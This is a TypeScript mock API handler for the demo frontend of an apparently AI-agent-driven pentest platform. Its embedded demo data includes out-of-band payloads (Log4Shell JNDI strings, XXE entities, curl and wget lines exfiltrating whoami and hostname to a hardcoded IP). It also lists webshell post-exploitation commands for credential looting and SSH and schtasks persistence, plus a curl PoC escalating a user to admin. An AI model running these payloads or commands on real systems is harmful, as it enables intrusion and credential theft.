    if (bound.available) return bound;
  }
  if (task.llm_profile_ids?.length) {
    if (task.active_llm_profile_id === undefined) {
      return {
        name: "",
        format: "",
        model: "",
        source: "task_chain",
        available: false,
        reason: "任务 LLM 配置链额度已耗尽",
      };
    }
    return mockProfileResolution(task.active_llm_profile_id, "task_chain");
  }
  const globalProfile = D.llmProfiles.find((item) => item.is_default);
  if (globalProfile) return mockProfileResolution(Number(globalProfile.id), "global_profile");
  return {
    name: "全局配置",
    format: D.llmConfig.provider,
    model: D.llmConfig.model,
    source: "environment",
    available: true,
  };
}

function bodyIDs(value: unknown): string[] {
  if (!Array.isArray(value)) return [];
  const ids = [...new Set(value.map((item) => String(item)).filter(Boolean))];
  if (ids.length > 100) throw new Error("批量操作最多支持 100 个 ID");
  return ids;
}

type MockIntentControlResult = { ok: boolean; state?: string; error?: string };
type MockWorkerMessage = {
  intentId: string;
  message: string;
  state: "open" | "running";
  activitySeq: number;
};

const mockWorkerMessages = new Map<string, MockWorkerMessage>();
let nextMockWorkerMessageActivitySeq = mockActivity.reduce((maximum, item) => Math.max(maximum, item.seq), 0) + 1;

function controlMockIntent(id: string, action: "pause" | "resume"): MockIntentControlResult {
  const intent = mockIntents.find((item) => item.id === id);
  if (!intent) return { ok: false, error: "意图不存在" };
  const requiredState = action === "pause" ? "running" : "paused";
  if (intent.inherited || intent.state !== requiredState) {
    return { ok: false, state: intent.state, error: "Worker 状态已变化" };
  }
  intent.state = action === "pause" ? "paused" : "open";
  return { ok: true, state: intent.state };
}

function sendMockWorkerMessage(
  id: string,
  message: string,
  requestId: string,
): MockIntentControlResult & { activitySeq?: number; requestId?: string } {
  const normalizedMessage = message.trim();
  const normalizedRequestId = requestId.trim();
  if (!normalizedRequestId) return { ok: false, error: "request_id 不能为空" };
  const previous = mockWorkerMessages.get(normalizedRequestId);
  if (previous) {
    if (previous.intentId !== id || previous.message !== normalizedMessage) {
      return { ok: false, error: "request_id 已用于其他 Worker 消息" };
    }
    return {
      ok: true,
      state: previous.state,
      activitySeq: previous.activitySeq,
      requestId: normalizedRequestId,
    };
  }
  const intent = mockIntents.find((item) => item.id === id);
  if (!intent) return { ok: false, error: "意图不存在" };
  if (intent.inherited || intent.state !== "paused") {
    return { ok: false, state: intent.state, error: "仅已暂停的 Worker 可以发送消息，请先暂停" };
  }
  if (!normalizedMessage) return { ok: false, state: intent.state, error: "消息不能为空" };
  if (Array.from(normalizedMessage).length > 4000) {
    return { ok: false, state: intent.state, error: "消息不能超过 4000 个字符" };
  }

  // The real endpoint transitions the intent paused->running, records the user turn,
  // and runs it in a dedicated goroutine outside the worker pool. Keep the mock in
  // sync: flip to running immediately and emit the visible user activity.
  intent.state = "running";
  const activitySeq = nextMockWorkerMessageActivitySeq++;
  const workerMessage: MockWorkerMessage = {
    intentId: id,
    message: normalizedMessage,
    state: "running",
    activitySeq,
  };
  mockWorkerMessages.set(normalizedRequestId, workerMessage);
  mockActivity.push({
    seq: activitySeq,
    intent_id: id,
    worker: "user",
    ts: new Date().toISOString(),
    kind: "user",
    summary: normalizedMessage,
    detail: normalizedMessage,
  } satisfies Activity);
  return {
    ok: true,
    state: workerMessage.state,
    activitySeq: workerMessage.activitySeq,
    requestId: normalizedRequestId,
  };
}

function controlMockTask(id: string, action: "pause" | "resume"): BatchControlItem {
  const task = mockTasks.find((item) => item.id === id);
  if (!task) return { id, ok: false, error: "任务不存在" };
  if (task.status === "done" || task.status === "failed" || task.status === "timeout") {
    return { id, ok: false, status: task.status, error: "终态任务不可控制" };
  }
  if (action === "pause") {
    if (task.paused || task.status === "paused") {
      return { id, ok: false, status: task.status, error: "任务已经暂停" };
    }
    task.paused = true;
    task.queued = false;
    task.status = "paused";
    task.engine_mode = "paused";
  } else {
    if (!task.paused && task.status !== "paused") {
      return { id, ok: false, status: task.status, error: "任务未暂停" };
    }
    task.paused = false;
    task.queued = false;
    task.status = "running";
    task.engine_mode = "exploring";
  }
  return { id, ok: true, status: task.status, queued: false };
}

function sortMockConversations() {
  mockConversations.sort((a, b) => {
    const aPinned = a.pinned_at ? 1 : 0;
    const bPinned = b.pinned_at ? 1 : 0;
    if (aPinned !== bPinned) return bPinned - aPinned;
    const aTime = a.pinned_at ?? a.updated_at;
    const bTime = b.pinned_at ?? b.updated_at;
    return bTime.localeCompare(aTime) || b.id - a.id;
  });
}

function sortMockTasks() {
  mockTasks.sort((a, b) => {
    const aPinned = a.pinned_at ? 1 : 0;
    const bPinned = b.pinned_at ? 1 : 0;
    if (aPinned !== bPinned) return bPinned - aPinned;
    if (a.pinned_at !== b.pinned_at) return (b.pinned_at ?? "").localeCompare(a.pinned_at ?? "");
    return b.id.localeCompare(a.id, undefined, { numeric: true });
  });
}

function normalizedTemplateName(value: unknown): string {
  return String(value ?? "")
    .trim()
    .split(/\s+/)
    .join(" ");
}

function parseBody(body?: BodyInit | null): Record<string, unknown> {
  if (typeof body !== "string") return {};
  try {
    return JSON.parse(body) as Record<string, unknown>;
  } catch {
    return {};
  }
}

const mockTaskShares = new Map<string, string>();

export async function mockHandle<T>(method: string, rawPath: string, body?: BodyInit | null): Promise<T> {
  advanceMockRetests();
  await delay();
  const [path, qs] = rawPath.split("?");
  const q = new URLSearchParams(qs ?? "");
  const seg = path.split("/").filter(Boolean); // ["exploration","activity"]
  const m = method.toUpperCase();
  const b = parseBody(body);
  return route(m, path, seg, q, b) as T;
}

// --- Agent 平台功能 mock 状态 ---
const mockRescan: Record<string, { enabled: boolean; interval_min: number; last_run_ms: number }> = {};
interface MockOob {
  token: string;
  created_at: number;
  note?: string;
  interactions: Record<string, unknown>[];
  http_url: string;
  dns_domain?: string;
  payloads: Record<string, string>;
}
const mockOob: MockOob[] = [];
function mockOobView(tok: string, note: string): MockOob {
  const host = "216.108.231.193";
  const base = "http://" + host + "/api/public/oob/" + tok;
  return {
    token: tok,
    created_at: Date.now(),
    note,
    interactions: [],
    http_url: base,
    dns_domain: tok + ".oob.example.com",
    payloads: {
      http_ssrf: base,
      curl: "curl " + base + "/$(whoami)",
      wget_dns: "wget http://" + host + "/api/public/oob/" + tok + "/`hostname`",
      xxe: '<!ENTITY % x SYSTEM "' + base + '/xxe"> %x;',
      log4shell_url: "${jndi:ldap://" + host + "/" + tok + "}",
      dns_domain: tok + ".oob.example.com",
      dns_curl: "curl http://" + tok + ".oob.example.com/",
      dns_nslookup: "nslookup $(whoami)." + tok + ".oob.example.com",
      log4shell_dns: "${jndi:dns://" + tok + ".oob.example.com}",
      xxe_dns: '<!ENTITY % x SYSTEM "http://' + tok + '.oob.example.com/x"> %x;',
    },
  };
}
function mockCopilot(os: string) {
  if (os === "windows") {
    return [
      { stage: "recon", command: "whoami /all", why: "当前用户、组与权限", risk: "low" },
      { stage: "recon", command: "systeminfo", why: "系统版本与补丁，匹配本地提权", risk: "low" },
      { stage: "privesc", command: "whoami /priv", why: "查看 SeImpersonate 等可利用特权", risk: "low" },
      { stage: "creds", command: "cmdkey /list", why: "已保存凭据，配合 runas /savecred", risk: "low" },
      {
        stage: "persist",
        command: "schtasks /create /tn Updater /tr <payload> /sc onlogon",
        why: "登录触发持久化",
        risk: "high",
      },
    ];
  }
  return [
    { stage: "recon", command: "id; uname -a; cat /etc/os-release", why: "当前身份与内核/发行版", risk: "low" },
    { stage: "recon", command: "sudo -n -l 2>/dev/null", why: "免密 sudo 规则，常见提权入口", risk: "low" },
    {
      stage: "privesc",
      command: "find / -perm -4000 -type f 2>/dev/null",
      why: "SUID 文件，寻找可滥用二进制",
      risk: "medium",
    },
    {
      stage: "privesc",
      command: "getcap -r / 2>/dev/null",
      why: "文件 capabilities，cap_setuid 可提权",
      risk: "medium",
    },
    {
      stage: "creds",
      command: "grep -RinE 'password|secret|api[_-]?key' /var/www 2>/dev/null | head",
      why: "Web 目录硬编码凭据",
      risk: "medium",
    },
    { stage: "loot", command: "cat /home/*/.aws/credentials 2>/dev/null", why: "云凭据搜集", risk: "medium" },
    { stage: "persist", command: "echo '<key>' >> ~/.ssh/authorized_keys", why: "写公钥实现 SSH 持久化", risk: "high" },
  ];
}

function route(m: string, path: string, seg: string[], q: URLSearchParams, b: Record<string, unknown>): unknown {
  const task = q.get("task") ?? undefined;

  // ===== Agent 平台功能（#6/#7/#8/#10/#11/#14）demo 分支 =====
  // #7 持续重扫
  // 源码审计（白盒）mock
  if (seg[0] === "tasks" && seg[2] === "code-source" && seg.length === 3 && m === "GET") {
    return { items: [] };
  }
  if (seg[0] === "tasks" && seg[2] === "code-source" && seg[3] === "github" && m === "POST") {
    return { ok: true, id: Math.floor(Math.random() * 1e6), file_count: 128, byte_size: 345678, note: "" };
  }
  if (seg[0] === "code-source" && seg.length === 2 && m === "DELETE") {
    return { ok: true };
  }
  if (seg[0] === "code-audit" && seg[1] === "new" && m === "POST") {
    return {
      ok: true,
      task_id: "t-acme-web",
      source_id: Math.floor(Math.random() * 1e6),
      stack: seg[2] === "github" ? "PHP / MySQL" : "Python / SQL",
      file_count: 128,
      byte_size: 345678,
      note: "",
    };
  }
  if (seg[0] === "tasks" && seg[2] === "rescan") {
    const id = seg[1];
    if (m === "PUT") {
      const enabled = !!b.enabled;
      const interval = typeof b.interval_min === "number" && b.interval_min >= 10 ? b.interval_min : 60;
      mockRescan[id] = { enabled, interval_min: interval, last_run_ms: 0 };
    }
    const cur = mockRescan[id] ?? { enabled: false, interval_min: 60, last_run_ms: 0 };
    return {
      ...cur,
      next_run_ms: cur.enabled ? (cur.last_run_ms || Date.now()) + cur.interval_min * 60000 : 0,
    };
  }
  // #10 回放分叉
  if (seg[0] === "tasks" && seg[2] === "fork" && m === "POST") {
    const parent = seg[1];
    const note = typeof b.note === "string" ? b.note : "";
    return {
      id: "t-fork-" + Math.random().toString(16).slice(2, 8),
      name: "分叉 · #" + parent,
      parent_id: parent,
      seed: "由任务 #" + parent + " 分叉" + (note ? "：" + note : "") + "。换一条路径重新推进。",
    };
  }
  // #11 编排派生（控制面）
  if (seg[0] === "tasks" && seg[2] === "orchestrate" && m === "POST") {
    const assignments = Array.isArray(b.assignments) ? (b.assignments as Record<string, unknown>[]) : [];
    return {
      parent_id: seg[1],
      strategy: typeof b.strategy === "string" ? b.strategy : "parallel",
      count: assignments.length,
      spawned: assignments.map((a, i) => ({
        id: "t-orch-" + Math.random().toString(16).slice(2, 8),
        name: "编排·第 " + (i + 1) + " 路",
        role: String(a.role ?? a.role_key ?? `第 ${i + 1} 路`),
        role_key: String(a.role_key ?? ""),
        angle: String(a.angle ?? "按角色职责自主推进"),
      })),
    };
  }
  // #11 多 Agent 协作
  if (seg[0] === "tasks" && seg[2] === "orchestration" && m === "GET") {
    return {
      parent: { id: seg[1], name: "Acme 官网与后台外部渗透", status: "running", goal: "拿到 acme.com 后台管理权限" },
      children: [
        {
          id: "t-sub-1",
          name: "子任务 · 子域爆破与资产测绘",
          status: "done",
          goal: "枚举 acme.com 全量子域",
          queued: false,
          paused: false,
        },
        {
          id: "t-sub-2",
          name: "子任务 · API 越权深挖",
          status: "running",
          goal: "围绕 /v1/orders 做 BOLA 验证",
          queued: false,
          paused: false,
        },
        {
          id: "t-sub-3",
          name: "子任务 · 源码泄露利用",
          status: "paused",
          goal: "从 .git 泄露还原源码找二次漏洞",
          queued: false,
          paused: true,
        },
      ],
      roles: [
        {
          key: "orchestrator",
          name: "编排主控",
          role: "orchestrator",
          description: "拆解目标、派生子任务、汇总结论",
          builtin: true,
        },
        { key: "recon", name: "侦察 Agent", role: "recon", description: "资产测绘与攻击面枚举", builtin: true },
        { key: "exploit", name: "利用 Agent", role: "exploit", description: "漏洞验证与利用", builtin: true },
        { key: "reporter", name: "报告 Agent", role: "reporter", description: "整理发现、生成交付报告", builtin: true },
      ],
    };
  }
  // #8 WebShell copilot
  if (path === "/webshell/copilot" && m === "POST") {
    const os = b.os === "windows" ? "windows" : "linux";
    return { os, suggestions: mockCopilot(os) };
  }
  // #14 浏览器 Agent 驾驶舱
  if (path === "/browser-agent/status" && m === "GET") {
    return {
      available: true,
      enabled: true,
      transport: "stdio",
      tools: [
        "browser_navigate",
        "browser_click",
        "browser_type",
        "browser_snapshot",
        "browser_screenshot",
        "browser_evaluate",
      ],
      tool_count: 6,
      health_error: "",
      capture_on: true,
      callback_host: "216.108.231.193",
      health_checked_at: Date.now() - 60000,
    };
  }
  // #6 OOB 带外监测
  if (path === "/oob/dns-config") {
    if (m === "PUT")
      return {
        enabled: !!b.enabled,
        zone: String(b.zone ?? ""),
        listen: String(b.listen ?? ""),
        answer_ip: String(b.answer_ip ?? ""),
      };
    return { enabled: false, zone: "oob.example.com", listen: "", answer_ip: "" };
  }
  if (path === "/oob/register" && m === "POST") {
    const tok = Math.random().toString(16).slice(2, 10);
    const t = mockOobView(tok, typeof b.note === "string" ? b.note : "");
    mockOob.unshift(t);
    return t;
  }
  if (path === "/oob/tokens" && m === "GET") {
    if (mockOob.length === 0) {
      const demo = mockOobView("a1b2c3d4", "示例令牌");
      demo.interactions = [
        {
          id: "i1",
          token: "a1b2c3d4",
          at: Date.now() - 120000,
          proto: "http",
          method: "GET",
          path: "/api/public/oob/a1b2c3d4/root",
          remote_ip: "203.0.113.9",
          ua: "curl/8.4.0",
          query: "",
        },
        {
          id: "i2",
          token: "a1b2c3d4",
          at: Date.now() - 30000,
          proto: "http",
          method: "GET",
          path: "/api/public/oob/a1b2c3d4/xxe",
          remote_ip: "203.0.113.9",
          ua: "Java/17",
          query: "",
        },
      ];
      mockOob.push(demo);
    }
    return { tokens: mockOob };
  }
  if (seg[0] === "oob" && seg[1] === "tokens" && seg[2]) {
    const tok = seg[2];
    if (m === "DELETE") {
      const i = mockOob.findIndex((t) => t.token === tok);
      if (i >= 0) mockOob.splice(i, 1);
      return { ok: true };
    }
    return mockOob.find((t) => t.token === tok) ?? mockOobView(tok, "");
  }

  // 攻击路径 / kill-chain（demo 静态示例）
  if (seg[0] === "tasks" && seg[2] === "exploit-chains" && m === "GET") {
    return {
      finding_count: 2,
      single_count: 2,
      combo_count: 1,
      verified_count: 1,
      chains: [
        {
          kind: "combo",
          title: "认证缺陷 + 越权 → 管理员接管",
          finding_ids: ["f-1", "f-9"],
          base_severity: "high",
          projected_impact: "critical",
          confidence: "high",
          knowledge_hint: "认证绕过 越权 垂直提权 管理员",
          chain_key: "mockcombo0001ab",
          summary: "认证缺陷取得任意低权会话，叠加越权写入把普通账户提权为管理员。",
          verification: {
            chain_key: "mockcombo0001ab",
            title: "认证缺陷 + 越权 → 管理员接管",
            status: "usable",
            impact: "critical",
            evidence:
              '第1步：用认证缺陷以任意邮箱登录拿到普通会话（200 + Set-Cookie session=…）。第2步：带该会话 PATCH /api/users/1002 {"role":"admin"} 返回 200，再次读取该用户 role=admin，整条链走通，可接管管理员。',
            poc: "# 1) 认证缺陷拿低权会话\ncurl -i -s https://api.acme.com/login \\\n  -d 'email=attacker@test.com&otp=000000'\n# → 200, Set-Cookie: session=eyJ...\n\n# 2) 越权写把自己提成 admin\ncurl -i -s -X PATCH https://api.acme.com/api/users/1002 \\\n  -H 'Cookie: session=eyJ...' \\\n  -H 'Content-Type: application/json' \\\n  --data '{\"role\":\"admin\"}'\n# → 200 OK，role 已变更为 admin，验证可用",
            updated_at: new Date().toISOString(),
          },
          steps: [
            {
              order: 1,
              stage: "立足点",
              action: "取得任意有效会话",
              technique: "认证缺陷登录为普通用户",
              precondition: "存在认证缺陷",
              outcome: "获得低权会话",
              risk: "medium",
            },
            {
              order: 2,
              stage: "升级",
              action: "越权改角色/接管",
              technique: "借越权写接口改角色或他人凭据",
              precondition: "存在越权写",
              outcome: "提权为管理员/接管账户",
              risk: "high",
            },
          ],
        },
        {
          kind: "single",
          title: "越权访问 → 批量数据 → 账户接管",
          finding_ids: ["f-1"],
          base_class: "BOLA",
          base_severity: "high",
          projected_impact: "high",
          confidence: "medium",
          knowledge_hint: "IDOR 越权 水平垂直 账户接管",
          chain_key: "mocksingle002cd",
          verification: {
            chain_key: "mocksingle002cd",
            title: "越权访问 → 批量数据 → 账户接管",
            status: "pending",
            impact: "",
            evidence: "",
            poc: "",
            updated_at: new Date().toISOString(),
          },
          summary: "基于该漏洞类别的标准升级路径，逐级评估可达的最终影响。",
          steps: [
            {
              order: 1,
              stage: "立足点",
              action: "确认对象可越权访问",
              technique: "遍历/篡改 id、UUID、引用，比对返回",
              precondition: "存在直接对象引用",
              outcome: "确认越权范围",
              risk: "low",
            },
            {
              order: 2,
              stage: "升级",
              action: "批量拉取他人数据",
              technique: "脚本化遍历，评估数据敏感度与量级",
              precondition: "越权读取有效",
              outcome: "批量泄露用户数据",
              risk: "medium",
            },
            {
              order: 3,
              stage: "升级",
              action: "越权写操作与接管",
              technique: "改他人邮箱/密码/角色，组合提权到管理员",
              precondition: "存在越权写入点",
              outcome: "账户接管/垂直提权",
              risk: "high",
            },
          ],
        },
      ],
    };
  }

  if (seg[0] === "tasks" && seg[2] === "attack-paths" && m === "GET") {
    return {
      paths: [
        {
          finding_id: "f-1",
          name: "订单接口越权访问（IDOR）",
          vulnclass: "BOLA",
          severity: "high",
          entry_asset: { id: "a1", type: "service", label: "https://api.acme.com" },
          target_asset: { id: "a2", type: "service", label: "GET https://api.acme.com/v1/orders/{id}" },
          step_count: 4,
          ts: new Date().toISOString(),
          steps: [
            {
              id: "n1",
              kind: "goal",
              state: "done",
              title: "评估 acme.com 对外 API 的鉴权与越权风险",
              ts: new Date().toISOString(),
              assets: [{ id: "a1", type: "service", label: "https://api.acme.com" }],
            },
            {
              id: "n2",
              kind: "intent",
              state: "done",
              title: "枚举 /v1/orders 接口并测试跨用户对象访问",
              ts: new Date().toISOString(),
            },
            {
              id: "n3",
              kind: "fact",
              state: "done",
              title: "更换 order_id 后仍返回 200 且含他人订单字段",
              ts: new Date().toISOString(),
            },
            {
              id: "n4",
              kind: "finding",
              state: "confirmed",
              severity: "high",
              title: "订单接口越权访问（IDOR）",
              ts: new Date().toISOString(),
              assets: [{ id: "a2", type: "service", label: "GET https://api.acme.com/v1/orders/{id}" }],
            },
          ],
        },
        {
          finding_id: "f-2",
          name: "登录接口反射型 XSS",
          vulnclass: "XSS",
          severity: "medium",
          entry_asset: { id: "a3", type: "service", label: "https://www.acme.com/login" },
          target_asset: { id: "a3", type: "service", label: "https://www.acme.com/login?next=" },
          step_count: 3,
          ts: new Date(Date.now() - 3600_000).toISOString(),
          steps: [
            {
              id: "m1",
              kind: "intent",
              state: "done",
              title: "探测 login 页面参数的输出编码",
              ts: new Date().toISOString(),
            },
            {
              id: "m2",
              kind: "fact",
              state: "done",
              title: "next 参数未转义直接回显到 DOM",
              ts: new Date().toISOString(),
            },
            {
              id: "m3",
              kind: "finding",
              state: "confirmed",
              severity: "medium",
              title: "登录接口反射型 XSS",
              ts: new Date().toISOString(),
              assets: [{ id: "a3", type: "service", label: "https://www.acme.com/login?next=" }],
            },
          ],
        },
      ],
    };
  }

  // 任务执行记录外部分享（demo 内存态，随刷新重置）
  if (seg[0] === "tasks" && seg[2] === "share") {
    const tid = seg[1];
    if (m === "DELETE") {
      mockTaskShares.delete(tid);
      return { shared: false };
    }
    if (m === "POST") {
      const tok = Math.random().toString(16).slice(2).padEnd(32, "0").slice(0, 32);
      mockTaskShares.set(tid, tok);
    }
    const tok = mockTaskShares.get(tid);
    if (!tok) return { shared: false };
    const rel = `/api/public/task-feed/${tid}?token=${tok}`;
    return {
      shared: true,
      token: tok,
      path: rel,
      url: (typeof window !== "undefined" ? window.location.origin : "") + rel,
      feed_md: (typeof window !== "undefined" ? window.location.origin : "") + rel + "&format=md",
      hint: "把此链接交给外部 Agent，GET 即可读到任务每一步；用 after=<游标> 增量拉取。",
    };
  }

  if (path === "/chat/mentions" && m === "GET") {
    const kind = q.get("kind") ?? "";
    const query = (q.get("q") ?? "").trim().toLowerCase();
    const candidates = [
      ...D.findings.map((finding, index) => ({
        kind: "finding",
        id: index + 1,
        label: finding.name || finding.vulnclass,
        description: `${finding.severity} · ${finding.summary}`,
      })),
      ...D.companies.map((company) => ({ kind: "company", id: company.id, label: company.name, description: "企业" })),
      ...D.assets.map((asset) => ({
        kind: asset.type,
        id: asset.id,
        label:
          asset.type === "endpoint"
            ? `${asset.method || "GET"} ${asset.url}`
            : asset.app_name || asset.url || asset.domain || asset.ip || asset.bundle_id || `资产 #${asset.id}`,
        description: [asset.type, asset.page_title, asset.service_name, asset.bundle_id, asset.ip]
          .filter(Boolean)
          .join(" · "),
      })),
    ];
    const filtered = candidates
      .filter(
        (item) =>
          (!kind || kind === item.kind || (kind === "asset" && item.kind !== "finding" && item.kind !== "company")) &&
          (!query || String(item.id) === query || `${item.label} ${item.description}`.toLowerCase().includes(query)),
      )
      .sort(
        (a, b) =>
          Number(String(b.id) === query) - Number(String(a.id) === query) ||
          b.id - a.id ||
          a.kind.localeCompare(b.kind),
      );
    const offset = Math.max(0, Number(q.get("cursor")) || 0);
    return {
      items: filtered.slice(offset, offset + 20),
      next_cursor: offset + 20 < filtered.length ? String(offset + 20) : undefined,
    };
  }

  // ── auth：让 demo 直接进主界面 ──
  if (path === "/auth/status") return { initialized: true };
  if (path === "/auth/login" || path === "/auth/init") return { token: "mock-demo" };
  if (path === "/auth/change-password") return { ok: true };
  // ── task cold archives ──
  if (path === "/task-archives" && m === "GET") {
    const page = Math.max(1, Number(q.get("page")) || 1);
    const size = Math.min(100, Math.max(1, Number(q.get("size")) || 20));
    const query = (q.get("q") ?? "").trim().toLowerCase();
    const state = (q.get("state") ?? "").trim();
    const filtered = mockTaskArchives.filter((archive) => {
      if (state && archive.state !== state) return false;
      if (!query) return true;
      return [archive.task_id, archive.task_name, archive.task_description].some((value) =>
        String(value ?? "")
          .toLowerCase()
          .includes(query),
      );
    });
    const offset = (page - 1) * size;
    return {
      items: filtered.slice(offset, offset + size).map(publicMockTaskArchive),
      total: filtered.length,
      page,
      size,
    };
  }
  if (seg[0] === "task-archives" && seg.length === 2 && m === "GET") {
    const archive = mockTaskArchives.find((item) => item.id === Number(seg[1]));
    if (!archive) throw new Error("归档不存在");
    return publicMockTaskArchive(archive);
  }
  if (seg[0] === "task-archives" && seg[2] === "restore" && seg.length === 3 && m === "POST") {
    const archive = mockTaskArchives.find((item) => item.id === Number(seg[1]));
    if (!archive) throw new Error("归档不存在");
    mockRestoreArchive(archive);
    return publicMockTaskArchive(archive);
  }
  if (seg[0] === "task-archives" && seg.length === 2 && m === "DELETE") {
    const archive = mockTaskArchives.find((item) => item.id === Number(seg[1]));
    if (!archive) throw new Error("归档不存在");
    mockDeleteArchive(archive);
    return publicMockTaskArchive(archive);
  }
  if (path === "/task-archives/restore/batch" && m === "POST") {
    const ids = bodyIDs(b.archive_ids).map(Number);
    const items = ids.map<ArchiveBatchItem>((id) => {
      const archive = mockTaskArchives.find((item) => item.id === id);
      if (!archive) return { id: String(id), archive_id: id, ok: false, queued: false, error: "归档不存在" };
      try {
        mockRestoreArchive(archive);
        return { id: String(id), archive_id: id, ok: true, queued: true };
      } catch (error) {
        return { id: String(id), archive_id: id, ok: false, queued: false, error: (error as Error).message };
      }
    });
    return { items };
  }
  if (path === "/task-archives/delete/batch" && m === "POST") {
    const ids = bodyIDs(b.archive_ids).map(Number);
    const items = ids.map<ArchiveBatchItem>((id) => {
      const archive = mockTaskArchives.find((item) => item.id === id);
      if (!archive) return { id: String(id), archive_id: id, ok: false, queued: false, error: "归档不存在" };
      try {
        mockDeleteArchive(archive);
        return { id: String(id), archive_id: id, ok: true, queued: true };
      } catch (error) {
        return { id: String(id), archive_id: id, ok: false, queued: false, error: (error as Error).message };
      }
    });
    return { items };
  }
  if (path === "/tasks/archive/batch" && m === "POST") {
    const requested = bodyIDs(b.task_ids);
    const selected = new Set(requested);
    const ordered: string[] = [];
    const visiting = new Set<string>();
    const visited = new Set<string>();
    const visit = (id: string) => {
      if (visited.has(id) || visiting.has(id)) return;
      visiting.add(id);
      for (const candidate of mockTasks) {
        if (!selected.has(candidate.id) || !(candidate.source_task_ids ?? []).map(String).includes(id)) continue;
        visit(candidate.id);
      }
      visiting.delete(id);
      visited.add(id);
      ordered.push(id);
    };
    for (const id of requested) visit(id);
    const byID = new Map<string, ArchiveBatchItem>();
    for (const id of ordered) {
      try {
        const archive = mockArchiveTask(id);
        byID.set(id, { id, archive_id: archive.id, ok: true, queued: true });
      } catch (error) {
        byID.set(id, { id, ok: false, queued: false, error: (error as Error).message });
      }
    }
    return { items: requested.map((id) => byID.get(id) ?? { id, ok: false, queued: false, error: "任务不存在" }) };
  }
  if (seg[0] === "tasks" && seg[2] === "archive" && seg.length === 3 && m === "POST") {
    return publicMockTaskArchive(mockArchiveTask(seg[1]));
  }

  // ── tasks ──
  if (path === "/tasks" && m === "GET") {
    sortMockTasks();
    return { tasks: mockTasks.map(publicMockTask), active: mockActiveTask };
  }
  if (path === "/tasks" && m === "POST") {
    let suffix = 1;
    while (mockTasks.some((item) => item.id === `t-new-${suffix}`)) suffix++;
    const id = `t-new-${suffix}`;
    const now = new Date();
    const profileIDs = [...((b.llm_profile_ids as number[] | undefined) ?? [])];
    const sourceTaskIDs = [...((b.source_task_ids as string[] | undefined) ?? [])];
    const companyIDs = [...new Set((b.company_ids as number[] | undefined) ?? [])];
    if (companyIDs.some((companyID) => !mockCompanies.some((company) => company.id === companyID))) {
      throw new Error("关联企业不存在或无效");
    }
    const categoryID = typeof b.category_id === "number" ? b.category_id : undefined;
    const category = categoryID === undefined ? undefined : mockTaskCategories.find((item) => item.id === categoryID);
    if (categoryID !== undefined && !category) throw new Error("任务分类不存在");
    const created: Task = {
      id,
      name: String(b.name ?? ""),
      category_id: category?.id,
      category_name: category?.name,
      description: String(b.description ?? "新任务"),
      goal: String(b.goal ?? ""),
      status: "created",
      created_at: now.toISOString(),
      created_unix: Math.floor(now.getTime() / 1000),
      paused: false,
      active: true,
      in_flight: 0,
      findings: { critical: 0, high: 0, medium: 0, low: 0 },
      stalled: false,
      goals_total: 0,
      goals_met: 0,
      engine_mode: "idle",
      tokens: { input_tokens: 0, output_tokens: 0, cache_read_tokens: 0, cache_write_tokens: 0 },
      llm_profile_id: profileIDs[0],
      llm_profile_ids: profileIDs,
      active_llm_profile_id: profileIDs[0],
      llm_failover_state: profileIDs.length ? "ready" : "default",
      source_task_ids: sourceTaskIDs,
      company_ids: companyIDs,
    };
    const numericTaskID = nextMockTaskAssetID++;
    mockTaskAssetIDs.set(id, numericTaskID);
    const selectedCompanies = new Set(companyIDs);
    for (const asset of mockAssets) {
      if (asset.company_id === undefined || !selectedCompanies.has(asset.company_id)) continue;
      if (!asset.task_ids.includes(numericTaskID)) asset.task_ids.push(numericTaskID);
      const company = mockCompanies.find((candidate) => candidate.id === asset.company_id);
      setMockTaskAssetSource(id, asset.id, {
        task_source: "company",
        task_source_summary: `任务创建时关联企业：${company?.name ?? `#${asset.company_id}`}`,
        task_source_node_id: undefined,
      });
    }
    for (const item of mockTasks) item.active = false;
    mockTasks.unshift(created);
    mockActiveTask = id;
    return created;
  }
  if (path === "/task-categories" && m === "GET") return { categories: mockTaskCategorySnapshot() };
  if (path === "/task-categories" && m === "POST") {
    const name = normalizedTemplateName(b.name);
    if (!name) throw new Error("分类名称不能为空");
    if (mockTaskCategories.some((category) => category.name.toLowerCase() === name.toLowerCase())) {
      throw new Error("分类名称已存在");
    }
    const now = new Date().toISOString();
    const category: TaskCategory = {
      id: mockTaskCategories.reduce((maximum, item) => Math.max(maximum, item.id), 0) + 1,
      name,
      task_count: 0,
      created_at: now,
      updated_at: now,
    };
    mockTaskCategories.push(category);
    return category;
  }
  if (seg[0] === "task-categories" && seg.length === 2 && m === "PATCH") {
    const category = mockTaskCategories.find((item) => item.id === Number(seg[1]));
    if (!category) throw new Error("任务分类不存在");
    const name = normalizedTemplateName(b.name);
    if (!name) throw new Error("分类名称不能为空");
    if (mockTaskCategories.some((item) => item.id !== category.id && item.name.toLowerCase() === name.toLowerCase())) {
      throw new Error("分类名称已存在");
    }
    category.name = name;
    category.updated_at = new Date().toISOString();
    for (const task of mockTasks) {
      if (task.category_id === category.id) task.category_name = name;
    }
    return { ...category, task_count: mockTasks.filter((task) => task.category_id === category.id).length };
  }
  if (seg[0] === "task-categories" && seg.length === 2 && m === "DELETE") {
    const categoryID = Number(seg[1]);
    const index = mockTaskCategories.findIndex((item) => item.id === categoryID);
    if (index < 0) throw new Error("任务分类不存在");
    mockTaskCategories.splice(index, 1);
    for (const task of mockTasks) {
      if (task.category_id !== categoryID) continue;
      task.category_id = undefined;
      task.category_name = undefined;
    }
    return { deleted: categoryID };
  }
  if (path === "/tasks/category/batch" && m === "POST") {
    const requested = Array.isArray(b.task_ids) ? b.task_ids.map(String) : [];
    const taskIDs = [...new Set(requested)];
    if (taskIDs.length === 0 || taskIDs.length > 100) throw new Error("task_ids 数量必须为 1-100");
    const categoryID = typeof b.category_id === "number" ? b.category_id : undefined;
    const category = categoryID === undefined ? undefined : mockTaskCategories.find((item) => item.id === categoryID);
    if (categoryID !== undefined && !category) throw new Error("任务分类不存在");
    const items = taskIDs.map((id) => {
      const task = mockTasks.find((item) => item.id === id);
      if (!task) return { id, ok: false, error: "task not found" };
      task.category_id = category?.id;
      task.category_name = category?.name;
      return { id, ok: true };
    });
    return {
      items,
      category: category ? mockTaskCategorySnapshot().find((item) => item.id === category.id) : null,
    };
  }
  if (seg[0] === "tasks" && seg[2] === "category" && seg.length === 3 && m === "PATCH") {
    const task = mockTasks.find((item) => item.id === seg[1]);
    if (!task) throw new Error("任务不存在");
    const categoryID = typeof b.category_id === "number" ? b.category_id : undefined;
    const category = categoryID === undefined ? undefined : mockTaskCategories.find((item) => item.id === categoryID);
    if (categoryID !== undefined && !category) throw new Error("任务分类不存在");
